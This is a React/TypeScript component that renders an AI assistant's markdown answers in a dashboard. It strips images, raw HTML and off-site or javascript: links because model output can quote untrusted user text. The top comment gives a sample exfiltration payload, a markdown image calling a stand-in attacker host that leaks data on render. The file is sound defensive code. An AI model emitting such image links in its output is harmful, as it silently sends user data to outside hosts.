'use client';

import Markdown, { type Components, type UrlTransform } from 'react-markdown';
import remarkGfm from 'remark-gfm';
import { cn } from '@/lib/utils';

/**
 * Model output rendered as GitHub-flavoured markdown. Answers can quote text that end users of
 * the tracked app control (labels, routes, typed values), so treat them as untrusted:
 * - raw HTML is never rendered (react-markdown escapes it);
 * - no images: `![](https://attacker/?q=…)` would load the moment it renders and leak data, so
 *   only the alt text is shown;
 * - links may only point at this dashboard (relative or same-origin http(s)); anything else,
 *   `javascript:` and `data:` included, loses its href.
 */
const urlTransform: UrlTransform = (url) => {
  const origin = typeof window === 'undefined' ? null : window.location.origin;
  const base = origin ?? 'http://clicklore.invalid';
  let parsed: URL;
  try {
    parsed = new URL(url, `${base}/`);
  } catch {
    return null;
  }
  if (parsed.protocol !== 'http:' && parsed.protocol !== 'https:') return null;
  if (parsed.origin !== base || parsed.pathname.startsWith('//')) return null;
  return `${parsed.pathname}${parsed.search}${parsed.hash}`;
};

const components: Components = {
  p: ({ node: _, ...props }) => <p className="my-2 first:mt-0 last:mb-0" {...props} />,
  ul: ({ node: _, ...props }) => (
    <ul className="my-2 list-disc space-y-1 pl-5 marker:text-muted-foreground" {...props} />
  ),
  ol: ({ node: _, ...props }) => (
    <ol className="my-2 list-decimal space-y-1 pl-5 marker:text-muted-foreground" {...props} />
  ),
  li: ({ node: _, ...props }) => <li className="pl-0.5" {...props} />,
  strong: ({ node: _, ...props }) => (
    <strong className="font-semibold text-foreground" {...props} />
  ),
  h1: ({ node: _, ...props }) => <h3 className="mt-4 mb-2 text-sm font-semibold" {...props} />,
  h2: ({ node: _, ...props }) => <h3 className="mt-4 mb-2 text-sm font-semibold" {...props} />,
  h3: ({ node: _, ...props }) => (
    <h3 className="mt-3 mb-1.5 text-[13px] font-semibold" {...props} />
  ),
  h4: ({ node: _, ...props }) => <h4 className="mt-3 mb-1 text-[13px] font-medium" {...props} />,
  a: ({ node: _, ...props }) => (
    <a
      className="font-medium text-ember-strong underline decoration-ember/40 underline-offset-2 hover:decoration-ember"
      {...props}
      target="_blank"
      rel="noopener noreferrer nofollow"
    />
  ),
  img: ({ alt }) => (alt ? <span className="text-muted-foreground">[{alt}]</span> : null),
  blockquote: ({ node: _, ...props }) => (
    <blockquote className="my-2 border-l-2 pl-3 text-muted-foreground" {...props} />
  ),
  hr: () => <hr className="my-3" />,
  code: ({ node: _, className, ...props }) => (
    <code
      className={cn(
        'rounded bg-muted px-1 py-0.5 font-mono text-[12px] [pre_&]:bg-transparent [pre_&]:p-0',
        className,
      )}
      {...props}
    />
  ),
  pre: ({ node: _, ...props }) => (
    <pre
      className="my-2 overflow-x-auto rounded-md border bg-muted/40 p-3 font-mono text-[12px] leading-relaxed"
      {...props}
    />
  ),
  table: ({ node: _, ...props }) => (
    <div className="my-2.5 overflow-x-auto rounded-md border">
      <table className="w-full border-collapse text-[12.5px]" {...props} />
    </div>
  ),
  thead: ({ node: _, ...props }) => <thead className="bg-muted/50" {...props} />,
  th: ({ node: _, style, ...props }) => (
    <th
      className="border-b px-2.5 py-1.5 text-left font-medium text-muted-foreground"
      style={style}
      {...props}
    />
  ),
  td: ({ node: _, style, ...props }) => (
    <td
      className="border-b px-2.5 py-1.5 tabular [tr:last-child_&]:border-b-0"
      style={style}
      {...props}
    />
  ),
};

export function AssistantMarkdown({ children }: { children: string }) {
  return (
    <div className="text-[13px] leading-relaxed text-foreground/90">
      <Markdown remarkPlugins={[remarkGfm]} components={components} urlTransform={urlTransform}>
        {children}
      </Markdown>
    </div>
  );
}
